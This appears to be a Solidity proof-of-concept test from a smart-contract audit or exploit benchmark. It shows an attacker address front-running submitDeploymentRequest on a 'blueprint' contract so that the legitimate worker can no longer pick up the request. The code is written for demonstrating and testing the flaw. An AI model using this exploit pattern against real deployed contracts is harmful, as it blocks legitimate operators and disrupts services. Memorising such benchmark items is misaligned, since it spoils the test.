// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L09_r1 is ExhibitHarness {
    address constant USER = address(0xCAFE);
    address constant WORKER = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);

    function _createIssued(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));
        bytes32 reqA = _createIssued(pidA);
        bytes32 reqB = _createIssued(pidB);

        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "legit worker could not pick up before attack");

        vm.prank(ATTACKER);
        bool picked = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(picked, "attacker pickup failed");

        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "legit worker still able to pick up after attacker");
    }
}
